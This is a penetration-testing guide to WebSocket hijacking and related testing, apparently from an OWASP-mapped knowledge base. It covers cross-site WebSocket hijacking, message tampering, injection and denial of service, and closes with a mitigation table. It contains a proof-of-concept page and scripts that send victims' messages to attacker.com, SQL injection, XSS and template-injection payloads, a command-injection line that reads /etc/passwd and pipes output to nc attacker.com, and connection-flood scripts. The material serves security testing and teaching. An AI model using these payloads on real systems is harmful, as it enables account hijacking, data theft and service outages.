# WebSocket Hijacking

> **OWASP Mapping:** WSTG-CLNT-10 — Testing for WebSockets
> **OWASP Top 10:** A01:2021 — Broken Access Control
> **CWE:** CWE-346
> **Detection Risk:** Low
> **Impact Risk:** High

---

## Strategic Overview

WebSocket connections upgrade from HTTP but operate on a fundamentally different protocol that lacks many of the security protections built into traditional HTTP request-response cycles. Once established, a WebSocket connection is a persistent, full-duplex channel where messages flow freely in both directions without per-message authentication or CSRF tokens. This creates a unique attack surface: if the initial handshake can be forged, the attacker gains persistent access to the authenticated channel.

Cross-Site WebSocket Hijacking (CSWSH) is the WebSocket equivalent of CSRF — an attacker's page initiates a WebSocket connection to the target application, and the browser automatically includes the victim's cookies in the handshake. If the server does not validate the `Origin` header, the attacker's page can send and receive messages through the victim's authenticated WebSocket session.

## Technical Deep-Dive

### WebSocket Handshake Analysis

The WebSocket connection begins with an HTTP upgrade request:

```http
GET /ws/chat HTTP/1.1
Host: target.com
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==
Sec-WebSocket-Version: 13
Origin: https://target.com
Cookie: session=abc123
```

Server response:

```http
HTTP/1.1 101 Switching Protocols
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Accept: s3pPLMBiTxaQ9kYGzzhZRbK+xOo=
```

Security-critical headers to examine:

- **Origin**: Indicates where the connection request originated. If the server does not validate this, CSWSH is possible.
- **Cookie**: Session cookies are automatically included. No CSRF token equivalent exists for WebSocket handshakes by default.
- **Sec-WebSocket-Key**: A base64-encoded random value used for protocol negotiation, NOT for authentication.

### Cross-Site WebSocket Hijacking (CSWSH)

#### Detection

1. Open the target application and establish a WebSocket connection
2. Note the handshake request in Burp's WebSocket history
3. Check if the `Origin` header is validated:
   - Change `Origin` to `https://attacker.com` and replay the handshake
   - If the server still responds with `101 Switching Protocols`, CSWSH is possible

#### Exploitation

Create an attacker page that connects to the victim's WebSocket endpoint:

```html
<!DOCTYPE html>
<html>
<head><title>CSWSH PoC</title></head>
<body>
<script>
var ws = new WebSocket('wss://target.com/ws/chat');

ws.onopen = function() {
  console.log('Connection established');
  // Send message as the victim
  ws.send(JSON.stringify({
    action: 'send_message',
    message: 'This is from the attacker'
  }));
};

ws.onmessage = function(event) {
  // Exfiltrate received messages to attacker server
  fetch('https://attacker.com/exfil', {
    method: 'POST',
    body: event.data,
    mode: 'no-cors'
  });
  console.log('Received: ' + event.data);
};

ws.onerror = function(err) {
  console.log('Error: ' + err);
};
</script>
<h1>Loading...</h1>
</body>
</html>
```

When the victim visits this page, their browser:

1. Initiates a WebSocket connection to `target.com`
2. Includes session cookies automatically
3. The attacker's JavaScript can send and receive messages through the victim's authenticated session

#### Exfiltrating Chat History

Many WebSocket applications send message history upon connection:

```javascript
var ws = new WebSocket('wss://target.com/ws/chat');
var messages = [];

ws.onmessage = function(event) {
  messages.push(event.data);
  // After collecting history, exfiltrate
  if (messages.length > 0) {
    fetch('https://attacker.com/exfil', {
      method: 'POST',
      body: JSON.stringify(messages),
      mode: 'no-cors'
    });
  }
};
```

### WebSocket Message Injection and Tampering

#### Intercepting Messages in Burp

1. **Proxy > WebSockets history**: View all WebSocket messages (both directions)
2. **Intercept**: Enable WebSocket interception in Proxy > Options > Intercept WebSocket messages
3. **Repeater**: Send individual WebSocket messages to Repeater for modification and replay

#### Message Tampering

Modify message fields to test authorization:

```json
// Original message
{"action": "view_profile", "user_id": 123}

// Tampered — IDOR via WebSocket
{"action": "view_profile", "user_id": 456}

// Tampered — privilege escalation
{"action": "admin_delete_user", "user_id": 789}

// Tampered — parameter manipulation
{"action": "transfer", "amount": 1, "to": "attacker"}
// Changed to:
{"action": "transfer", "amount": 99999, "to": "attacker"}
```

### Authentication and Authorization Testing

WebSocket connections often have weaker auth than REST APIs:

#### Connection-Level Auth Gaps

```
1. Establish connection with valid session
2. Invalidate session (logout, change password)
3. Send messages on the existing WebSocket — does the server still accept them?
4. If yes: the server does not validate session state per-message
```

#### Message-Level Authorization

```
1. Connect as a low-privilege user
2. Send messages that should require higher privileges
3. Test accessing other users' resources via WebSocket messages
4. Test admin-only actions through WebSocket
```

#### Token-in-URL Authentication

Some applications pass tokens in the WebSocket URL:

```
wss://target.com/ws/chat?token=eyJhbGc...
```

Check if:

- The token is logged in server access logs (security risk)
- The token can be reused after expiry
- The token can be brute-forced
- The token leaks via Referer header on the upgrade page

### WebSocket-Specific Injection

#### SQL Injection via WebSocket

```json
// Normal message
{"action": "search", "query": "test"}

// SQLi payload
{"action": "search", "query": "test' OR 1=1--"}
{"action": "search", "query": "test' UNION SELECT username,password FROM users--"}
```

#### XSS via WebSocket

If WebSocket messages are rendered in the DOM:

```json
{"action": "send_message", "message": "<img src=x onerror=alert(document.domain)>"}
{"action": "send_message", "message": "<script>alert(1)</script>"}
```

This results in stored XSS if the message is persisted and shown to other users.

#### Command Injection via WebSocket

```json
{"action": "ping", "host": "127.0.0.1; cat /etc/passwd"}
{"action": "execute", "command": "ls|nc attacker.com 4444"}
```

#### Server-Side Template Injection via WebSocket

```json
{"action": "render_template", "template": "{{7*7}}"}
{"action": "render_template", "template": "${7*7}"}
```

### WebSocket Denial of Service

```javascript
// Rapid connection/disconnection
for (var i = 0; i < 1000; i++) {
  var ws = new WebSocket('wss://target.com/ws');
}

// Large message flood
var ws = new WebSocket('wss://target.com/ws');
ws.onopen = function() {
  var payload = 'A'.repeat(1024 * 1024); // 1MB message
  setInterval(function() { ws.send(payload); }, 10);
};
```

### Secure WebSocket (WSS) Downgrade

Check if the application accepts `ws://` (unencrypted) connections:

```javascript
// Try connecting without TLS
var ws = new WebSocket('ws://target.com/ws/chat');
```

If successful, messages can be intercepted by a network attacker.

### Burp Suite WebSocket Workflow

1. **History**: Proxy > WebSockets history shows all WebSocket connections and messages
2. **Intercept**: Enable per-message interception to modify messages in real-time
3. **Repeater**: Right-click a WebSocket message > Send to Repeater. Modify and resend individual messages.
4. **Intruder**: WebSocket messages cannot be directly sent to Intruder, but you can script payload iteration using Burp extensions
5. **Extensions**: "WebSocket Turbo Intruder" BApp for automated WebSocket message fuzzing
6. **Match and Replace**: Create rules to automatically modify WebSocket messages passing through the proxy

### Testing Checklist

```
[ ] Analyze WebSocket handshake for Origin validation
[ ] Test CSWSH by connecting from attacker-controlled origin
[ ] Check authentication mechanism (cookie, token, custom header)
[ ] Test session validity after logout/expiry
[ ] Test message-level authorization (IDOR, privilege escalation)
[ ] Fuzz message parameters for injection (SQLi, XSS, command injection)
[ ] Check if ws:// (unencrypted) connections are accepted
[ ] Test rate limiting on WebSocket messages
[ ] Verify message input validation and output encoding
[ ] Test large message handling (DoS potential)
```

## Detection & Mitigation Awareness

Effective WebSocket security controls:

| Control | Purpose |
|---|---|
| Origin header validation | Prevents CSWSH |
| Per-message authentication tokens | Prevents session fixation after handshake |
| Message-level authorization | Prevents privilege escalation |
| Input validation on message fields | Prevents injection attacks |
| Output encoding when rendering messages | Prevents XSS |
| Rate limiting | Prevents DoS |
| WSS (TLS) enforcement | Prevents interception |
| Connection timeout/idle disconnect | Limits persistent session abuse |

Detection is difficult because:

- WebSocket traffic is persistent and high-volume
- Messages are not individually logged by most WAFs
- Binary WebSocket frames are harder to inspect
- Standard HTTP security tooling often does not cover WebSocket

## Cross-References

- [WebSocket Testing (API)](../09-api-and-modern-stack/websocket-testing.md) — Server-side WebSocket security
- [CSRF](csrf.md) — CSWSH is the WebSocket equivalent of CSRF
- [Stored XSS](xss-stored.md) — XSS via WebSocket messages

## References

- OWASP Testing Guide: Testing for WebSockets (WSTG-CLNT-10)
- PortSwigger Web Security Academy: WebSocket vulnerabilities
- CWE-346: Origin Validation Error
- RFC 6455: The WebSocket Protocol
- "Cross-Site WebSocket Hijacking" — Christian Schneider
